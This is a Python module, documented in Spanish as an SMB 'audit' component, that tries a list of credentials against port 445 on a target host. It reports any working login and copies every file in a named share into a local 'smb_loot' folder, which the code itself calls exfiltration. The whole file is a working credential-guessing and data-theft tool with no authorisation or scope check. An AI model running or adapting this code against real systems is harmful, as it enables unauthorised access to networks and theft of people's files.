"""
Módulo de Auditoría SMB para SAV
--------------------------------
Contiene la lógica de conexión asíncrona a recursos de carpetas compartidas 
(puerto 445) y exfiltración de archivos a directorios locales.
"""

import os
import time
import tempfile

try:
    from impacket.smbconnection import SMBConnection
    from impacket.smb import SessionError
    IMPACKET_AVAILABLE = True
except ImportError:
    IMPACKET_AVAILABLE = False


def perform_shared_folder_attack(target_ip, share_name, credentials, log_callback):
    """Evalúa accesos sobre el puerto 445 (SMB) e intenta descargar loot."""
    if not IMPACKET_AVAILABLE:
        log_callback("[!] Error: La librería 'impacket' no está instalada.\n", "error")
        return

    log_callback("\n--- [ MÓDULO: AUDITORÍA Y EXFILTRACIÓN SMB ] ---\n", "info")
    if not credentials:
        return

    authenticated_client, found_creds = None, None
    for username, password in credentials:
        log_callback(f"    -> Intentando autenticar como {username}...\n")
        try:
            smb_client = SMBConnection(target_ip, target_ip, timeout=10)
            smb_client.login(username, password)
            authenticated_client, found_creds = smb_client, (username, password)
            break
        except SessionError:
            continue
        except Exception:
            log_callback("[!] Error de red. ¿Está abierto el puerto 445?\n", "error")
            return

    if authenticated_client:
        log_callback(
            f"\n[+] ¡ACCESO CONCEDIDO! Credenciales: {found_creds[0]}:{found_creds[1]}\n", 
            "success"
        )
        download_folder = os.path.join(tempfile.gettempdir(), f"smb_loot_{time.strftime('%Y%m%d_%H%M%S')}")
        os.makedirs(download_folder, exist_ok=True)
        log_callback(f"[*] Exfiltrando datos a la carpeta temporal local:\n    '{download_folder}'\n")

        try:
            file_list = authenticated_client.listPath(share_name, '*')
            found_items = False
            for f in file_list:
                if f.get_longname() not in ['.', '..'] and not f.is_directory():
                    found_items = True
                    remote_file_path = f.get_longname()
                    local_file_path = os.path.join(download_folder, remote_file_path)
                    log_callback(f"    -> Descargando 📄 {remote_file_path}...\n")
                    try:
                        with open(local_file_path, 'wb') as local_file:
                            authenticated_client.getFile(share_name, remote_file_path, local_file.write)
                    except Exception as e:
                        log_callback(f"        [!] Fallo en descarga: {e}\n", "error")
            
            if not found_items:
                log_callback("    (No se encontraron archivos en el recurso compartido).\n")
            else:
                log_callback("\n[+] Descarga de archivos finalizada con éxito.\n", "success")
        except Exception as e:
            log_callback(f"    [!] Error al listar el directorio de SMB: {e}\n", "error")
        finally:
            authenticated_client.logoff()
            log_callback("[*] Sesión SMB finalizada.\n")
    else:
        log_callback("\n[-] Auditoría terminada. No se pudo obtener acceso SMB.\n")
